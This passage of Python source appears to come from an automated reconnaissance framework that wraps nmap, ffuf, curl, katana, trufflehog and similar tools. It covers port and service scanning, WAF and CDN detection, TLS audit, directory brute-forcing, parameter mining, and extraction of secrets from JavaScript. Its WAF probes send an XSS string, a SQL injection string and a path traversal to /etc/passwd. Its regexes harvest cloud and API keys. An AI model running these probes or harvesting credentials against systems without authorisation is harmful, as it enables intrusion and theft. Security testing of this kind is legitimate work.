        A("scan nmap top", "output/ports_nmap.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "--top-ports", "{top_ports}", "-T4", "--open", "-oG", "-", "{host}"])], post=dedupe),
        A("scan udp", "output/ports_udp.txt", [("nmap", "nmap", ["nmap", "-Pn", "-sU", "--top-ports", "50", "-T4", "--open", "-oG", "-", "{host}"])], post=dedupe, timeout="long"),
        A("scan live", "output/ports_live.txt", [("naabu", "naabu", ["naabu", "-list", "{targets}", "-top-ports", "{top_ports}", "-silent"])], post=sort_unique),
        A("scan verify", "output/ports_verify.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sT", "--open", "-p", "22,80,443,445,3306,5432,6379,8080,8443,9200", "-oG", "-", "{host}"])], post=dedupe),
        A("scan firewall", "output/ports_filtered.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sA", "--top-ports", "200", "-T4", "-oG", "-", "{host}"])], post=dedupe),
        A("scan banner", "output/ports_banner.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sV", "--version-intensity", "2", "--top-ports", "100", "-oG", "-", "{host}"])], post=dedupe, timeout="long"),
        A("scan summary", "output/ports_summary.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sS", "-O", "--osscan-limit", "--top-ports", "50", "-oG", "-", "{host}"])], post=dedupe, timeout="long"),
    ])

cap("surface.service-id", "Service and daemon identification", "probe",
    [("target", True, None), ("port", False, "80")],
    ["nmap", "curl", "nc", "tlsx"],
    [
        A("id service", "output/service.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sV", "-sC", "-p", "{port}", "--script", "banner,http-title,http-headers", "-oN", "-", "{host}"])], post=dedupe),
        A("id scripts", "output/service_scripts.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "default,vuln", "-oN", "-", "{host}"])], post=dedupe, timeout="long"),
        A("id banner", "output/service_banner.txt", [("nc", "nc", ["nc", "-nv", "-w", "5", "{host}", "{port}"])], timeout="short"),
        A("id http", "output/service_http.txt", [("curl", "curl", cu("{url}"))], post=dedupe),
        A("id cert", "output/service_cert.txt", [("tlsx", "tlsx", ["tlsx", "-host", "{host}:{port}", "-san", "-cn", "-expired", "-self-signed", "-silent"])], post=dedupe),
        A("id ssh", "output/service_ssh.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "22", "--script", "ssh2-enum-algos,ssh-hostkey", "-oN", "-", "{host}"])], post=dedupe),
        A("id smb", "output/service_smb.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "445", "--script", "smb-os-discovery,smb2-security-mode", "-oN", "-", "{host}"])], post=dedupe),
        A("id db", "output/service_db.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "1433,3306,5432,6379,9200,27017", "--script", "banner", "-oN", "-", "{host}"])], post=dedupe),
        A("id udp", "output/service_udp.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sU", "-p", "53,69,123,161,500", "--script", "banner", "-oN", "-", "{host}"])], post=dedupe, timeout="long"),
        A("id os", "output/service_os.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-O", "--osscan-guess", "-oN", "-", "{host}"])], post=dedupe, timeout="long"),
        A("id ttl", "output/service_ttl.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "--packet-trace", "-p", "{port}", "-oN", "-", "{host}"])], post=dedupe),
    ])

cap("surface.tech-detect", "Technology and framework fingerprinting", "fingerprint",
    [("target", True, None)],
    ["whatweb", "curl", "nmap"],
    [
        A("tech whatweb", "output/tech_whatweb.txt", [("whatweb", "whatweb", ["whatweb", "--color=never", "-a", "3", "{url}"])], post=strip_ansi),
        A("tech headers", "output/tech_headers.txt", [("curl", "curl", cu("-X", "HEAD", "{url}"))], post=dedupe),
        A("tech meta", "output/tech_meta.txt", [("curl", "curl", cuo("{url}"))], post=dedupe),
        A("tech generator", "output/tech_generator.txt", [("curl", "curl", cuo("{url}"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"generator|wp-content|drupal|joomla|laravel|csrf|spring|jsessionid|asp.net", l, re.I))),
        A("tech cms", "output/tech_cms.txt", [("curl", "curl", cuo("-w", "\n%{http_code}\n", "{url}/wp-login.php", "{url}/administrator/", "{url}/user/login"))], post=dedupe),
        A("tech framework", "output/tech_framework.txt", [("curl", "curl", cuo("{url}/composer.json", "{url}/package.json", "{url}/Gemfile", "{url}/requirements.txt"))], post=dedupe),
        A("tech server", "output/tech_server.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "http-server-header,http-git", "-oN", "-", "{host}"])], post=dedupe),
        A("tech favicon", "output/tech_favicon.txt", [("curl", "curl", cuo("-w", "\n%{http_code} %{size_download}\n", "{url}/favicon.ico"))], post=dedupe),
        A("tech cookies", "output/tech_cookies.txt", [("curl", "curl", cu("-D", "-", "{url}"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"set-cookie|server|x-powered|x-aspnet|x-generator", l, re.I))),
        A("tech robots", "output/tech_robots.txt", [("curl", "curl", cuo("{url}/robots.txt"))], post=dedupe),
        A("tech errors", "output/tech_errors.txt", [("curl", "curl", cuo("{url}/does-not-exist-84n"))], post=dedupe),
    ])

cap("surface.waf-detect", "WAF, proxy and filtering detection", "fingerprint",
    [("target", True, None)],
    ["wafw00f", "curl", "nmap"],
    [
        A("waf probe", "output/waf.txt", [("wafw00f", "wafw00f", ["wafw00f", "-a", "{url}"])], post=strip_ansi),
        A("waf nmap", "output/waf_nmap.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "http-waf-detect,http-waf-fingerprint", "-oN", "-", "{host}"])], post=dedupe),
        A("waf headers", "output/waf_headers.txt", [("curl", "curl", cu("-X", "HEAD", "{url}"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"server|via|x-cache|x-sucuri|cf-ray|akamai|incap|barra|waf", l, re.I))),
        A("waf block", "output/waf_block.txt", [("curl", "curl", cuo("{url}/?x=<script>alert(1)</script>"))], post=dedupe),
        A("waf quote", "output/waf_quote.txt", [("curl", "curl", cuo("{url}/?q=%27%20OR%201%3D1--"))], post=dedupe),
        A("waf traversal", "output/waf_traversal.txt", [("curl", "curl", cuo("{url}/?f=../../../../etc/passwd"))], post=dedupe),
        A("waf long", "output/waf_long.txt", [("curl", "curl", cuo("-w", "\n%{http_code} %{size_download}\n", "{url}/?p=" + "A" * 4000))], post=dedupe),
        A("waf method", "output/waf_method.txt", [("curl", "curl", cu("-X", "TRACE", "{url}"))], post=dedupe),
        A("waf rate", "output/waf_rate.txt", [("curl", "curl", cuo("-w", "%{http_code} %{time_total}\n", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}"))]),
        A("waf status", "output/waf_status.txt", [("curl", "curl", cuo("-o", "/dev/null", "-w", "%{http_code}\n", "{url}/.htaccess", "{url}/.git/config", "{url}/admin"))], post=dedupe),
        A("waf verdict", "output/waf_verdict.txt", [("curl", "curl", cuo("-o", "/dev/null", "-w", "baseline=%{http_code}\n", "{url}"))]),
    ])

cap("surface.cdn-detect", "CDN, edge and origin exposure", "fingerprint",
    [("target", True, None)],
    ["cdncheck", "dig", "curl"],
    [
        A("cdn check", "output/cdn.txt", [("cdncheck", "cdncheck", ["cdncheck", "-i", "{host}", "-silent", "-resp"])], post=dedupe),
        A("cdn cname", "output/cdn_cname.txt", [("dig", "dig", ["dig", "+short", "CNAME", "{host}"])], post=sort_unique),
        A("cdn a", "output/cdn_a.txt", [("dig", "dig", ["dig", "+short", "A", "{host}"])], post=sort_unique),
        A("cdn ns", "output/cdn_ns.txt", [("dig", "dig", ["dig", "+short", "NS", "{host}"])], post=sort_unique),
        A("cdn mx", "output/cdn_mx.txt", [("dig", "dig", ["dig", "+short", "MX", "{host}"])], post=sort_unique),
        A("cdn txt", "output/cdn_txt.txt", [("dig", "dig", ["dig", "+short", "TXT", "{host}"])], post=dedupe),
        A("cdn headers", "output/cdn_headers.txt", [("curl", "curl", cu("-X", "HEAD", "{url}"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"via|server|cf-ray|x-cache|x-served-by|x-amz|x-fastly|x-azure", l, re.I))),
        A("cdn cert", "output/cdn_cert.txt", [("curl", "curl", cuo("-v", "https://{host}", "-o", "/dev/null"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"subject:|issuer:|CN=", l))),
        A("cdn origin", "output/cdn_origin.txt", [("dig", "dig", ["dig", "+short", "A", "direct.{host}"])], post=sort_unique),
        A("cdn redirect", "output/cdn_redirect.txt", [("curl", "curl", cuo("-w", "\n%{url_effective} %{http_code}\n", "http://{host}"))]),
        A("cdn verdict", "output/cdn_verdict.txt", [("curl", "curl", cuo("-w", "\n%{remote_ip} %{http_code}\n", "{url}"))]),
    ])

cap("surface.tls-audit", "TLS configuration and certificate audit", "fingerprint",
    [("target", True, None), ("port", False, "443")],
    ["tlsx", "sslscan", "testssl.sh", "openssl", "jarm"],
    [
        A("tls grab", "output/tls.txt", [("tlsx", "tlsx", ["tlsx", "-host", "{host}:{port}", "-san", "-cn", "-so", "-expired", "-self-signed", "-tls-version", "-cipher", "-silent"])], post=dedupe),
        A("tls scan", "output/tls_scan.txt", [("sslscan", "sslscan", ["sslscan", "--no-colour", "{host}:{port}"])], post=strip_ansi),
        A("tls testssl", "output/tls_testssl.txt", [("testssl.sh", "testssl.sh", ["testssl.sh", "--quiet", "--color", "0", "{host}:{port}"])], post=strip_ansi, timeout="long"),
        A("tls cert", "output/tls_cert.txt", [("openssl", "openssl", ["openssl", "s_client", "-connect", "{host}:{port}", "-servername", "{host}", "-showcerts"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"subject=|issuer=|notBefore|notAfter|BEGIN CERT", l))),
        A("tls protocols", "output/tls_protocols.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "ssl-enum-ciphers", "-oN", "-", "{host}"])], post=dedupe, timeout="long"),
        A("tls jarm", "output/tls_jarm.txt", [("jarm", "jarm", ["jarm", "{host}:{port}"])], post=dedupe),
        A("tls heartbleed", "output/tls_heartbleed.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "ssl-heartbleed,ssl-poodle,ssl-dh-params", "-oN", "-", "{host}"])], post=dedupe),
        A("tls expiry", "output/tls_expiry.txt", [("openssl", "openssl", ["openssl", "s_client", "-connect", "{host}:{port}", "-servername", "{host}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"notAfter|verify", l))),
        A("tls san", "output/tls_san.txt", [("openssl", "openssl", ["openssl", "s_client", "-connect", "{host}:{port}", "-servername", "{host}"])], post=lambda t: "\n".join(l for l in t.splitlines() if "DNS:" in l)),
        A("tls chain", "output/tls_chain.txt", [("openssl", "openssl", ["openssl", "s_client", "-connect", "{host}:{port}", "-servername", "{host}", "-CAfile", "/etc/ssl/certs/ca-certificates.crt"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"depth=|verify", l))),
        A("tls grade", "output/tls_grade.txt", [("testssl.sh", "testssl.sh", ["testssl.sh", "--quiet", "--severity", "LOW", "{host}:{port}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"LOW|MEDIUM|HIGH|CRITICAL|offered", l)), timeout="long"),
    ])

cap("surface.favicon-hash", "Favicon fingerprint and product matching", "fingerprint",
    [("target", True, None)],
    ["curl", "python3"],
    [
        A("fav fetch", "output/favicon.txt", [("curl", "curl", ["curl", "-sk", "-o", "{artifacts}/favicon.ico", "-w", "%{http_code} %{size_download} %{content_type}\n", "{url}/favicon.ico"])]),
        A("fav mmh3", "output/favicon_mmh3.txt", [("python3", "python3", ["python3", "-c", "import sys,mmh3,base64;d=open(sys.argv[1],'rb').read();print(mmh3.hash(base64.encodebytes(d)))", "{artifacts}/favicon.ico"])]),
        A("fav sha256", "output/favicon_sha256.txt", [("sha256sum", "sha256sum", ["sha256sum", "{artifacts}/favicon.ico"])]),
        A("fav md5", "output/favicon_md5.txt", [("md5sum", "md5sum", ["md5sum", "{artifacts}/favicon.ico"])]),
        A("fav paths", "output/favicon_paths.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{size_download} %{url_effective}\n", "{url}/favicon.png", "{url}/apple-touch-icon.png", "{url}/images/favicon.ico", "{url}/static/favicon.ico"])], post=dedupe),
        A("fav default", "output/favicon_default.txt", [("curl", "curl", ["curl", "-sk", "-o", "{artifacts}/favicon_root.ico", "-w", "%{http_code} %{size_download}\n", "{root}/favicon.ico"])]),
        A("fav 404", "output/favicon_404.txt", [("curl", "curl", ["curl", "-sk", "-o", "{artifacts}/favicon_404.ico", "-w", "%{http_code} %{size_download}\n", "{url}/zzz-not-found.ico"])]),
        A("fav size", "output/favicon_size.txt", [("stat", "stat", ["stat", "-c", "%s %n", "{artifacts}/favicon.ico"])]),
        A("fav type", "output/favicon_type.txt", [("file", "file", ["file", "{artifacts}/favicon.ico"])]),
        A("fav html", "output/favicon_html.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"favicon|apple-touch|shortcut icon", l, re.I))),
        A("fav verdict", "output/favicon_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "root=%{http_code} host=%{remote_ip}\n", "{url}/favicon.ico"])]),
    ])

cap("surface.vhost-enum", "Virtual host and routing enumeration", "discovery",
    [("target", True, None)],
    ["ffuf", "gobuster", "curl"],
    [
        A("vhost fuzz", "output/vhost.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}", "-H", "Host: FUZZ.{host}", "-w", "{wl:vhost}", "-mc", "all", "-ac", "-acc", "-t", "40", "-timeout", "12", "-s"])], post=sort_unique, timeout="crawl"),
        A("vhost gobuster", "output/vhost_gobuster.txt", [("gobuster", "gobuster", ["gobuster", "vhost", "-u", "{url}", "-w", "{wl:vhost}", "--append-domain", "-q"])], post=sort_unique, timeout="crawl"),
        A("vhost header", "output/vhost_header.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}", "{url}"])], post=dedupe),
        A("vhost wildcard", "output/vhost_wildcard.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: zzz-not-real.{host}", "{url}"])], post=dedupe),
        A("vhost default", "output/vhost_default.txt", [("curl", "curl", ["curl", "-sk", "-i", "{root}"])], post=dedupe),
        A("vhost ip", "output/vhost_ip.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}", "{root}"])], post=dedupe),
        A("vhost xfh", "output/vhost_xfh.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Forwarded-Host: internal.{host}", "{url}"])], post=dedupe),
        A("vhost abs", "output/vhost_abs.txt", [("curl", "curl", ["curl", "-sk", "-i", "{root}/"])], post=dedupe),
        A("vhost tls", "output/vhost_tls.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}", "{base}/"])], post=dedupe),
        A("vhost paths", "output/vhost_paths.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:paths}", "-mc", "200,301,302,401,403", "-ac", "-s"])], post=sort_unique, timeout="crawl"),
        A("vhost verdict", "output/vhost_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "host=%{http_code} base=%{remote_ip}\n", "{url}"])]),
    ])

cap("surface.dir-brute", "Directory and file content discovery", "discovery",
    [("target", True, None), ("threads", False, "40")],
    ["ffuf", "feroxbuster", "dirsearch", "gobuster"],
    [
        A("dir ffuf", "output/dirs.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:dirs}", "-mc", "200,204,301,302,307,401,403", "-ac", "-acc", "-t", "{threads}", "-timeout", "12", "-s", "-of", "json", "-o", "{artifacts}/dirs.json"])], post=sort_unique, timeout="crawl"),
        A("dir files", "output/files.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:files}", "-mc", "200,204,301,302,401,403", "-ac", "-acc", "-s"])], post=sort_unique, timeout="crawl"),
        A("dir ferox", "output/dirs_ferox.txt", [("feroxbuster", "feroxbuster", ["feroxbuster", "-u", "{url}", "-w", "{wl:dirs}", "-t", "{threads}", "-d", "2", "-s", "200", "204", "301", "302", "307", "401", "403", "--no-state", "-q"])], post=sort_unique, timeout="crawl"),
        A("dir dirsearch", "output/dirs_dirsearch.txt", [("dirsearch", "dirsearch", ["dirsearch", "-u", "{url}", "-w", "{wl:dirs}", "-t", "{threads}", "--format=plain", "-q"])], post=sort_unique, timeout="crawl"),
        A("dir gobuster", "output/dirs_gobuster.txt", [("gobuster", "gobuster", ["gobuster", "dir", "-u", "{url}", "-w", "{wl:dirs}", "-t", "{threads}", "-q", "--no-error"])], post=sort_unique, timeout="crawl"),
        A("dir ext", "output/dirs_ext.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:files}", "-e", ".php,.bak,.old,.txt,.zip", "-mc", "200,301,302,403", "-ac", "-s"])], post=sort_unique, timeout="crawl"),
        A("dir backup", "output/dirs_backup.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/indexFUZZ", "-w", "{wl:backup}", "-mc", "200,301,302,403", "-ac", "-s"])], post=sort_unique),
        A("dir recursive", "output/dirs_recursive.txt", [("feroxbuster", "feroxbuster", ["feroxbuster", "-u", "{url}", "-w", "{wl:dirs}", "-d", "3", "-t", "{threads}", "--no-state", "-q", "-C", "404"])], post=sort_unique, timeout="crawl"),
        A("dir status", "output/dirs_status.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:paths}", "-mc", "all", "-ac", "-s", "-v"])], post=dedupe, timeout="crawl"),
        A("dir dedupe", "output/dirs_unique.txt", [("sort", "sort", ["sort", "-u", "{artifacts}/dirs.json"])], post=dedupe),
        A("dir chain", "output/dirs_chain.txt", [("httpx", "httpx", ["httpx", "-silent", "-l", "{targets}", "-mc", "all", "-status-code", "-title"])], post=dedupe),
    ], discover=discover_dirs)

cap("surface.param-mine", "Parameter discovery and reflection testing", "discovery",
    [("target", True, None)],
    ["arjun", "x8", "paramspider", "ffuf", "curl"],
    [
        A("param arjun", "output/params.txt", [("arjun", "arjun", ["arjun", "-u", "{url}", "-m", "GET,POST", "-t", "20", "--stable"])], post=strip_ansi, timeout="crawl"),
        A("param x8", "output/params_x8.txt", [("x8", "x8", ["x8", "-u", "{url}", "-w", "{wl:params}", "-m", "GET"])], post=strip_ansi, timeout="crawl"),
        A("param spider", "output/params_spider.txt", [("paramspider", "paramspider", ["paramspider", "-d", "{host}", "--quiet"])], post=dedupe),
        A("param fuzz", "output/params_fuzz.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/?FUZZ=1", "-w", "{wl:params}", "-mc", "all", "-ac", "-fs", "0", "-s"])], post=sort_unique),
        A("param reflect", "output/params_reflect.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/?FUZZ=84nreflect", "-w", "{wl:params}", "-mr", "84nreflect", "-s"])], post=sort_unique),
        A("param base", "output/params_base.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"[?&]([a-zA-Z0-9_\-]{1,30})=", t))))),
        A("param post", "output/params_post.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}", "-X", "POST", "-d", "FUZZ=1", "-w", "{wl:params}", "-mc", "all", "-ac", "-s"])], post=sort_unique),
        A("param json", "output/params_json.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"FUZZ\":1}", "-w", "{wl:params}", "-mc", "all", "-ac", "-s"])], post=sort_unique),
        A("param head", "output/params_head.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}", "-H", "FUZZ: 1", "-w", "{wl:params}", "-mc", "all", "-ac", "-s"])], post=sort_unique),
        A("param live", "output/params_live.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{targets}", "-w", "{wl:params}", "-mc", "all", "-ac", "-s"])], post=sort_unique, timeout="crawl"),
        A("param verdict", "output/params_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "len=%{size_download} code=%{http_code}\n", "{url}"])]),
    ], discover=discover_params)

cap("surface.js-crawl", "JavaScript-aware crawling and endpoint harvest", "discovery",
    [("target", True, None), ("depth", False, "3")],
    ["katana", "hakrawler", "gospider"],
    [
        A("js katana", "output/crawl.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "{depth}", "-jc", "-kf", "all", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js headless", "output/crawl_headless.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "2", "-jc", "-hl", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js hakrawler", "output/crawl_hakrawler.txt", [("hakrawler", "hakrawler", ["hakrawler", "-url", "{url}", "-depth", "{depth}", "-plain"])], post=sort_unique, timeout="crawl"),
        A("js gospider", "output/crawl_gospider.txt", [("gospider", "gospider", ["gospider", "-s", "{url}", "-d", "{depth}", "-c", "10", "--no-robots", "-q"])], post=sort_unique, timeout="crawl"),
        A("js files", "output/js_files.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "{depth}", "-em", "js", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js forms", "output/forms.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "2", "-aff", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js scope", "output/crawl_scope.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "{depth}", "-fs", "rdn", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js known", "output/crawl_known.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "2", "-fs", "rdn", "-silent", "-passive"])], post=sort_unique, timeout="crawl"),
        A("js robots", "output/crawl_robots.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "1", "-silent", "-kf", "none"])], post=sort_unique),
        A("js unique", "output/crawl_unique.txt", [("sort", "sort", ["sort", "-u", "{artifacts}/live_targets.txt"])], post=dedupe),
        A("js verdict", "output/crawl_verdict.txt", [("wc", "wc", ["wc", "-l", "{artifacts}/live_targets.txt"])]),
    ], discover=discover_live)

cap("surface.js-extract", "Endpoint, secret and key extraction from JS", "discovery",
    [("target", True, None)],
    ["curl", "trufflehog", "gitleaks"],
    [
        A("ext endpoints", "output/ext_endpoints.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"[\"'](/[A-Za-z0-9_\-./?=&]{2,80})[\"']", t))))),
        A("ext urls", "output/ext_urls.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=grep_urls),
        A("ext secrets", "output/ext_secrets.txt", [("trufflehog", "trufflehog", ["trufflehog", "filesystem", "{artifacts}", "--no-update", "--json"])], post=json_pretty, timeout="long"),
        A("ext gitleaks", "output/ext_gitleaks.txt", [("gitleaks", "gitleaks", ["gitleaks", "detect", "-s", "{artifacts}", "-v", "--no-git"])], post=strip_ansi),
        A("ext keys", "output/ext_keys.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"(AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_[A-Za-z0-9]{16,}|eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})", t))))),
        A("ext buckets", "output/ext_buckets.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"([a-z0-9.\-]+\.s3[.\-][a-z0-9\-]*\.amazonaws\.com|storage\.googleapis\.com/[a-z0-9._\-]+)", t))))),
        A("ext emails", "output/ext_emails.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}", t))))),
        A("ext comments", "output/ext_comments.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"TODO|FIXME|HACK|XXX|debug|password|token", l, re.I))),
        A("ext sourcemap", "output/ext_sourcemap.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}.map"])]),
        A("ext hash", "output/ext_hash.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: hashlib.sha256(t.encode()).hexdigest()),
        A("ext verdict", "output/ext_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "len=%{size_download}\n", "{url}"])]),
    ])

cap("surface.url-harvest", "Historical URL and asset harvesting", "discovery",
    [("target", True, None)],
    ["gau", "waymore", "waybackurls"],
    [
        A("hist gau", "output/hist.txt", [("gau", "gau", ["gau", "--threads", "10", "--subs", "{host}"])], post=sort_unique, timeout="crawl"),
        A("hist waymore", "output/hist_waymore.txt", [("waymore", "waymore", ["waymore", "-i", "{host}", "-mode", "U", "-oU", "{artifacts}/waymore.txt"])], timeout="crawl"),
        A("hist wayback", "output/hist_wayback.txt", [("waybackurls", "waybackurls", ["waybackurls", "{host}"])], post=sort_unique, timeout="crawl"),
        A("hist params", "output/hist_params.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(l for l in t.splitlines() if "=" in l))), timeout="crawl"),
        A("hist files", "output/hist_files.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(l for l in t.splitlines() if re.search(r"\.(js|json|xml|zip|bak|sql|pdf|env|config)$", l)))), timeout="crawl"),
        A("hist api", "output/hist_api.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(l for l in t.splitlines() if re.search(r"/api/|/v1/|/v2/|/graphql", l)))), timeout="crawl"),
        A("hist admin", "output/hist_admin.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(l for l in t.splitlines() if re.search(r"admin|manage|console|dashboard|debug", l, re.I)))), timeout="crawl"),
        A("hist hosts", "output/hist_hosts.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(urllib.parse.urlsplit(l).hostname or "" for l in t.splitlines() if l.startswith("http")))), timeout="crawl"),
        A("hist ext", "output/hist_ext.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set((l.rsplit(".", 1)[-1] if "." in l.split("?")[0] else "none") for l in t.splitlines()))), timeout="crawl"),
        A("hist count", "output/hist_count.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: str(len([l for l in t.splitlines() if l.strip()])), timeout="crawl"),
        A("hist verdict", "output/hist_verdict.txt", [("gau", "gau", ["gau", "--threads", "5", "{host}"])], post=dedupe, timeout="crawl"),
    ])

cap("surface.robots-sitemap", "Well-known file and policy disclosure", "discovery",
    [("target", True, None)],
    ["curl"],
    [
        A("well robots", "output/robots.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/robots.txt"])]),
        A("well sitemap", "output/sitemap.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/sitemap.xml"])]),
        A("well security", "output/security.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/.well-known/security.txt"])]),
        A("well humans", "output/humans.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/humans.txt"])]),
        A("well ads", "output/ads.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/ads.txt"])]),
        A("well crossdomain", "output/crossdomain.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/crossdomain.xml"])]),
        A("well clientaccess", "output/clientaccess.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/clientaccesspolicy.xml"])]),
        A("well wellknown", "output/wellknown.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/.well-known/", "{url}/.well-known/openid-configuration", "{url}/.well-known/change-password"])], post=dedupe),
        A("well manifest", "output/manifest.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/manifest.json"])]),
        A("well sitemapindex", "output/sitemapindex.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/sitemap_index.xml"])]),
        A("well verdict", "output/well_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "robots=%{http_code}\n", "{url}/robots.txt"])]),
    ])

cap("surface.api-schema", "API schema, docs and console exposure", "discovery",
    [("target", True, None)],
    ["curl", "nuclei"],
    [
        A("api swagger", "output/api_swagger.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/swagger.json", "{url}/swagger/v1/swagger.json", "{url}/api/swagger.json"])], post=dedupe),
        A("api openapi", "output/api_openapi.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/openapi.json", "{url}/openapi.yaml", "{url}/api-docs"])], post=dedupe),
        A("api graphql", "output/api_graphql.txt", [("curl", "curl", ["curl", "-sk", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"query\":\"{__schema{types{name}}}\"}", "{url}/graphql"])]),
